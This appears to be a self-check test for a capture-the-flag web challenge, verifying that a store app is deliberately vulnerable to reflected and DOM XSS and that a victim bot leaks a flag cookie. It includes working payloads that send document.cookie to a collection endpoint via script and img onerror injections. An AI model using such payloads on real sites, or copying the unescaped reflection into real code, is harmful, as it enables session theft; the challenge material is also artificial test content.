// Self-check: verifies the XSS is genuinely present (unescaped reflection in
// attribute + script contexts, plus DOM sink), the share→queue flow, and the
// /collect → impact wiring. Optionally runs the real bot (jsdom) end-to-end
// if jsdom is installed.
import assert from "node:assert/strict";
import { createStoreServer } from "../app/server.js";

const FLAG = "RP{washington-beach-store_k1_selftest}";
const events = [];
const srv = createStoreServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => {
    events.push({ event, evidence });
    return { ok: true, status: 200 };
  },
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const get = async (p) => {
  const res = await fetch(base + p);
  return { status: res.status, body: await res.text() };
};
const post = async (p, f) => {
  const res = await fetch(base + p, {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams(f).toString(),
  });
  return { status: res.status, body: await res.text() };
};

try {
  assert.equal((await get("/health")).status, 200);

  // --- Reflected XSS present in BOTH contexts (unescaped) ---
  const payload = `"><script>XSS1</script>`;
  const r = await get("/search?q=" + encodeURIComponent(payload));
  assert.ok(r.body.includes(`value=""><script>XSS1</script>`), "attribute-context reflection not unescaped");
  const jsPayload = `";XSS2;//`;
  const r2 = await get("/search?q=" + encodeURIComponent(jsPayload));
  assert.ok(r2.body.includes(`var searchTerm = "";XSS2;//";`), "script-context reflection not unescaped");

  // --- DOM XSS sink present on homepage ---
  const home = await get("/");
  assert.match(home.body, /innerHTML\s*=\s*"Welcome back, "\s*\+\s*frag/);

  // --- share → queue flow ---
  const link = `/search?q=${encodeURIComponent(payload)}`;
  await post("/share", { url: link });
  const q = JSON.parse((await get("/internal/queue")).body);
  assert.equal(q.pending.length, 1);
  assert.equal(q.pending[0].url, link);

  // --- exfil sink → impact.proven when the flag token is leaked ---
  const steal = await get(`/collect?c=${encodeURIComponent("support_token=" + FLAG)}`);
  assert.equal(steal.status, 200);
  const impact = events.filter((e) => e.event === "impact.proven");
  assert.equal(impact.length, 1);

  // benign cookie must NOT trigger impact
  await get(`/collect?c=${encodeURIComponent("theme=dark")}`);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);

  // --- collector shows what was exfiltrated (player's request bin) ---
  const bin = await get("/collector");
  assert.ok(bin.body.includes(FLAG), "collector does not show captured data");

  // --- OPTIONAL: real victim-bot execution (bot/bot.js via jsdom), if installed ---
  let jsdomRan = false;
  try {
    const { visit } = await import("../bot/bot.js");
    const before = (await get("/collector")).body.split("support_token=").length;
    const malicious = `/search?q=${encodeURIComponent(
      `"><script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>`
    )}`;
    assert.equal(await visit(malicious, { storeUrl: base, token: FLAG, dwellMs: 600 }), true);
    // classic <img onerror> payload must also fire in the bot
    const imgPayload = `/search?q=${encodeURIComponent(`"><img src=x onerror="fetch('/collect?c='+encodeURIComponent(document.cookie))">`)}`;
    await visit(imgPayload, { storeUrl: base, token: FLAG, dwellMs: 600 });
    const afterImg = (await get("/collector")).body.split("support_token=").length;
    assert.ok(afterImg > before + 1, "img onerror payload did not leak");
    // out-of-scope links are refused
    assert.equal(await visit("http://evil.example/x", { storeUrl: base, token: FLAG, dwellMs: 10 }), false);
    const after = (await get("/collector")).body.split("support_token=").length;
    assert.ok(after > before, "live bot visit did not leak the support_token");
    jsdomRan = true;
  } catch (e) {
    if (e && e.code === "ERR_MODULE_NOT_FOUND") {
      console.log("  (jsdom not installed — run `npm install` in bot/ to include the live bot check)");
    } else {
      throw e;
    }
  }

  console.log(`OK: washington-beach-store self-check passed${jsdomRan ? " (incl. live bot)" : ""}`);
} finally {
  srv.close();
}
